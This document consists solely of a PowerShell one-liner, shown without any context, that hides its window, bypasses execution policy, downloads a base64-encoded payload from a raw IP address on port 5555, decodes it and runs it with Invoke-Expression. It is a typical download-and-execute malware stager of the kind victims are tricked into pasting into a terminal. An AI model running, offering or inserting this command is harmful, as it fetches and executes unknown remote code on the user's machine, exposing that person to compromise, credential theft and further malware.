powershell -w h -ep bypass -c "IEX([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String((iwr 'http://82.115.7.144:5555/p'))))"

